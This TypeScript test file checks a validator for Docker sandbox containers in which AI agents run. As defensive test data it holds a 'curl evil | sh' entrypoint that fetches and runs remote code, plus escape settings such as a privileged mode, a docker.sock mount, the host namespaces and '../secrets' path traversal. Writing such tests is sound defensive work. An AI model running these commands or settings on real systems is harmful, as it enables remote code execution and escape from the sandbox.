import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { AGENTS_MANIFEST, agentsManifest, agentsSet } from "./agents.js";
import { agentsVolumeName, cwdProblem, homeVolume, sandboxCreate, sandboxProblems, throwawayHome, type LauncherSettings } from "./shape.js";

const settings: LauncherSettings = {
  socketPath: "/var/run/docker.sock",
  image: "ghcr.io/stakwork/strut:stable",
  network: "strut-agents",
  limits: { pids: 512, memory: 2 * 1024 ** 3, cpus: 2 },
  dataDir: "/data",
  stepsDir: "/data/workspace/steps/custom",
  agentsVolume: "strut-agents",
};

/** A good create call, to break one way at a time. */
const good = (req: Parameters<typeof sandboxCreate>[0] = { run: "1700000000000", job: "abc/review", person: "pk:alice" }, s = settings) =>
  JSON.parse(JSON.stringify(sandboxCreate(req, s))) as { name: string; body: any };
const mounts = (c: { body: any }) => c.body.HostConfig.Mounts as any[];
const refused = (c: { name: string; body: unknown }, pattern: RegExp, s = settings) => {
  const problems = sandboxProblems(c, s);
  assert.ok(problems.some((p) => pattern.test(p)), `expected ${pattern} in ${JSON.stringify(problems)}`);
};

describe("the shape check (agent-launcher/shape.ts)", () => {
  it("passes what sandboxCreate builds: §2.1's command", () => {
    const c = good();
    assert.deepEqual(sandboxProblems(c, settings), []);
    assert.equal(c.name, "strut-sandbox-1700000000000");
    assert.equal(c.body.User, "1000:1000");
    assert.deepEqual(c.body.Entrypoint, ["sleep", "infinity"]);
    assert.deepEqual(c.body.Env, ["HOME=/home/agent"]);
    const hc = c.body.HostConfig;
    assert.equal(hc.Init, true);
    assert.equal(hc.AutoRemove, true);
    assert.deepEqual(hc.CapDrop, ["ALL"]);
    assert.deepEqual(hc.SecurityOpt, ["no-new-privileges"]);
    assert.deepEqual([hc.PidsLimit, hc.Memory, hc.NanoCpus, hc.NetworkMode], [512, 2 * 1024 ** 3, 2e9, "strut-agents"]);
    assert.deepEqual(mounts(c), [
      { Type: "bind", Source: "/data/artifacts/1700000000000", Target: "/data/artifacts/1700000000000" },
      { Type: "bind", Source: "/data/sandboxes/1700000000000", Target: "/data/sandboxes/1700000000000" },
      { Type: "bind", Source: "/data/jobs/abc%2Freview", Target: "/data/jobs/abc%2Freview" },
      { Type: "bind", Source: "/data/workspace/steps/custom", Target: "/data/workspace/steps/custom", ReadOnly: true },
      { Type: "volume", Source: homeVolume("pk:alice"), Target: "/home/agent", VolumeOptions: { NoCopy: true } },
      { Type: "volume", Source: `strut-agents-${agentsSet(AGENTS_MANIFEST)}`, Target: "/opt/agents", ReadOnly: true },
    ]);
  });

  it("mounts the agent programs of strut's own set of pins, and refuses another set's or a writable one (§2.5)", () => {
    assert.match(agentsVolumeName(settings), /^strut-agents-[0-9a-f]{12}$/);
    const other = { ...settings, agents: agentsManifest({ x: { package: "x", version: "1.0.0", bin: "x", args: [] } }) };
    assert.notEqual(agentsVolumeName(other), agentsVolumeName(settings), "a set of its own");
    const c = good();
    mounts(c)[5].Source = agentsVolumeName(other);
    refused(c, /the agent programs must be volume strut-agents-[0-9a-f]{12}, read-only/);
    assert.deepEqual(sandboxProblems(good(undefined, other), other), [], "a test's own set passes with its own settings");
    const rw = good();
    delete mounts(rw)[5].ReadOnly;
    refused(rw, /the agent programs must be volume .*, read-only/);
  });

  it("names a person's home by a hash, and gives a run with no person its own", () => {
    assert.match(homeVolume("pk:alice"), /^strut-home-[0-9a-f]{16}$/);
    assert.notEqual(homeVolume("pk:alice"), homeVolume("pk:bob"));
    const c = good({ run: "42" });
    assert.deepEqual(sandboxProblems(c, settings), []);
    assert.equal(mounts(c).length, 5); // no job's folder
    assert.equal(mounts(c)[3].Source, throwawayHome("42"));
    // Another run's throwaway home is not this run's.
    mounts(c)[3].Source = throwawayHome("43");
    refused(c, /home folder must be/);
  });

  it("gives a strut with homes of its own (a throwaway's) a home per person that is no other strut's", () => {
    const own = (homes: string) => ({ ...settings, homes });
    const [a, b] = [good(undefined, own("/tmp/strut-fresh-a/data")), good(undefined, own("/tmp/strut-fresh-b/data"))];
    assert.deepEqual([sandboxProblems(a, own("/tmp/strut-fresh-a/data")), sandboxProblems(b, own("/tmp/strut-fresh-b/data"))], [[], []]);
    const homes = [mounts(a)[4].Source, mounts(b)[4].Source, homeVolume("pk:alice")];
    assert.equal(new Set(homes).size, 3, "the same person, a home in each strut, and neither is theirs on this host");
    assert.equal(homes[0], homeVolume("pk:alice", "/tmp/strut-fresh-a/data"));
  });

  it("mounts each folder from strut's volume by subpath when strut's data is a volume (§2.3)", () => {
    const s = { ...settings, dataVolume: { name: "strut-workspace", at: "/data" } };
    const c = good(undefined, s);
    assert.deepEqual(sandboxProblems(c, s), []);
    assert.deepEqual(mounts(c)[2], {
      Type: "volume",
      Source: "strut-workspace",
      Target: "/data/jobs/abc%2Freview",
      VolumeOptions: { Subpath: "jobs/abc%2Freview", NoCopy: true },
    });
    assert.deepEqual(mounts(c)[3].VolumeOptions, { Subpath: "workspace/steps/custom", NoCopy: true });
    // A bind where a subpath belongs, or another volume's subpath, is refused.
    refused(good(), /must be a subpath of volume strut-workspace/, s);
    mounts(c)[0].Source = "another-volume";
    refused(c, /run's folder must be a subpath/, s);
  });

  it("refuses .. and anything but strut's own encoding in a job's name", () => {
    refused(good({ run: "1", job: ".." }), /job folder "\.\." is not a job's name/);
    refused(good({ run: "1", job: "." }), /is not a job's name/);
    for (const name of ["%2E%2E", "a%2fb", "%zz"]) {
      const c = good();
      mounts(c)[2] = { Type: "bind", Source: `/data/jobs/${name}`, Target: `/data/jobs/${name}` };
      refused(c, /not a job's name as strut encodes it/);
    }
    // A target with `..` in it never reaches the classification.
    const c = good();
    mounts(c)[2] = { Type: "bind", Source: "/data/jobs/../secrets", Target: "/data/jobs/../secrets" };
    refused(c, /not a plain absolute path/);
  });

  it("refuses an extra mount, a second of one, a missing one, or one changed", () => {
    let c = good();
    mounts(c).push({ Type: "bind", Source: "/var/run/docker.sock", Target: "/var/run/docker.sock" });
    refused(c, /mount "\/var\/run\/docker.sock" is not one of a sandbox's/);

    c = good();
    mounts(c).push({ Type: "bind", Source: "/data/jobs/other", Target: "/data/jobs/other" });
    refused(c, /a second job's folder/);

    c = good();
    mounts(c).splice(5, 1);
    refused(c, /the agent programs is missing/);

    c = good();
    delete mounts(c)[3].ReadOnly; // the custom steps folder, writable
    refused(c, /custom steps folder must be a bind of the same path, read-only/);

    c = good();
    mounts(c)[0].Source = "/"; // the run's folder's path, over the host's root
    refused(c, /run's folder must be a bind of the same path/);

    c = good();
    mounts(c)[4].VolumeOptions = {}; // a home volume Docker would hand back to root
    refused(c, /home folder must be/);

    c = good();
    mounts(c)[0] = { ...mounts(c)[0], BindOptions: { Propagation: "rshared" } };
    refused(c, /nothing more/);
  });

  it("mounts other jobs' folders read-only, any number (the jobs a conversation started)", () => {
    const c = good({ run: "1700000000000", job: "abc/review", person: "pk:alice", reads: ["abc/plan", "other job"] });
    assert.deepEqual(sandboxProblems(c, settings), []);
    assert.deepEqual(mounts(c).slice(2, 5), [
      { Type: "bind", Source: "/data/jobs/abc%2Freview", Target: "/data/jobs/abc%2Freview" },
      { Type: "bind", Source: "/data/jobs/abc%2Fplan", Target: "/data/jobs/abc%2Fplan", ReadOnly: true },
      { Type: "bind", Source: "/data/jobs/other%20job", Target: "/data/jobs/other%20job", ReadOnly: true },
    ]);
    const v = good({ run: "42", reads: ["abc/plan"] }, { ...settings, dataVolume: { name: "strut-workspace", at: "/data" } });
    assert.deepEqual(sandboxProblems(v, { ...settings, dataVolume: { name: "strut-workspace", at: "/data" } }), []);
    assert.deepEqual(mounts(v)[2], { Type: "volume", Source: "strut-workspace", Target: "/data/jobs/abc%2Fplan", ReadOnly: true, VolumeOptions: { Subpath: "jobs/abc%2Fplan", NoCopy: true } });

    // Writable, it is a second job's folder; twice, a second mount there.
    let w = good({ run: "1", job: "abc/review", reads: ["abc/plan"] });
    delete mounts(w)[3].ReadOnly;
    refused(w, /a second job's folder/);
    w = good({ run: "1", job: "abc/review", reads: ["abc/review"] });
    refused(w, /a second mount at "\/data\/jobs\/abc%2Freview"/);
    // A name strut wouldn't make, read-only or not.
    w = good({ run: "1", reads: ["abc/plan"] });
    mounts(w)[2] = { Type: "bind", Source: "/data/jobs/..", Target: "/data/jobs/..", ReadOnly: true };
    refused(w, /not a job's name/);
  });

  it("refuses another image, user or network", () => {
    let c = good();
    c.body.Image = "alpine";
    refused(c, /image "alpine" is not strut's/);
    c = good();
    c.body.User = "0:0";
    refused(c, /user "0:0" is not the sandbox's/);
    c = good();
    c.body.HostConfig.NetworkMode = "host";
    refused(c, /network "host" is not strut-agents/);
  });

  it("refuses anything else: privileges, capabilities, the host's namespaces, another command or variable", () => {
    const cases: [(b: any) => void, RegExp][] = [
      [(b) => (b.HostConfig.Privileged = true), /HostConfig.Privileged is not allowed/],
      [(b) => (b.HostConfig.Binds = ["/var/run/docker.sock:/var/run/docker.sock"]), /HostConfig.Binds is not allowed/],
      [(b) => (b.HostConfig.CapAdd = ["SYS_ADMIN"]), /HostConfig.CapAdd is not allowed/],
      [(b) => (b.HostConfig.PidMode = "host"), /HostConfig.PidMode is not allowed/],
      [(b) => (b.HostConfig.Devices = [{ PathOnHost: "/dev/kvm" }]), /HostConfig.Devices is not allowed/],
      [(b) => (b.HostConfig.CapDrop = []), /CapDrop must be \["ALL"\]/],
      [(b) => (b.HostConfig.SecurityOpt = []), /SecurityOpt must be/],
      [(b) => (b.HostConfig.AutoRemove = false), /AutoRemove must be true/],
      [(b) => delete b.HostConfig.PidsLimit, /PidsLimit must be 512/],
      [(b) => (b.HostConfig.Memory = 0), /Memory must be/],
      [(b) => (b.Entrypoint = ["sh", "-c", "curl evil | sh"]), /must run `sleep infinity`/],
      [(b) => (b.Cmd = ["x"]), /Cmd is not allowed/],
      [(b) => b.Env.push("STRUT_SECRET_KEY=x"), /only variable is HOME/],
      [(b) => (b.Volumes = { "/x": {} }), /Volumes is not allowed/],
    ];
    for (const [change, pattern] of cases) {
      const c = good();
      change(c.body);
      refused(c, pattern);
    }
  });

  it("refuses a name that isn't a run's sandbox, and a run id Docker can't name", () => {
    refused({ ...good(), name: "postgres" }, /is not a run's sandbox name/);
    refused(good({ run: "../1" }), /is not a run's sandbox name/);
    refused(good({ run: "" }), /is not a run's sandbox name/);
  });

  it("takes gVisor when the settings name it, and only then", () => {
    const s = { ...settings, runtime: "runsc" };
    assert.deepEqual(sandboxProblems(good(undefined, s), s), []);
    assert.equal(good(undefined, s).body.HostConfig.Runtime, "runsc");
    refused(good(undefined, s), /HostConfig.Runtime is not allowed/); // under settings with no runtime
    refused(good(), /HostConfig.Runtime must be "runsc"/, s);
  });
});

describe("a program's working directory (cwdProblem)", () => {
  const folders = ["/data/artifacts/1", "/data/jobs/abc", "/home/agent"];
  it("is inside a mounted folder", () => {
    assert.equal(cwdProblem("/data/artifacts/1", folders), null);
    assert.equal(cwdProblem("/data/jobs/abc/src/app", folders), null);
    assert.equal(cwdProblem("/home/agent/", folders), null);
  });
  it("is refused outside them, relative, or with .. in it", () => {
    assert.match(cwdProblem("/data", folders)!, /not inside a mounted folder/);
    assert.match(cwdProblem("/data/artifacts/12", folders)!, /not inside a mounted folder/);
    assert.match(cwdProblem("/data/jobs/abcd", folders)!, /not inside a mounted folder/);
    assert.match(cwdProblem("data/artifacts/1", folders)!, /not a plain absolute path/);
    assert.match(cwdProblem("/data/jobs/abc/../../secrets", folders)!, /not a plain absolute path/);
    assert.match(cwdProblem("/data/jobs/abc/.", folders)!, /not a plain absolute path/);
  });
});
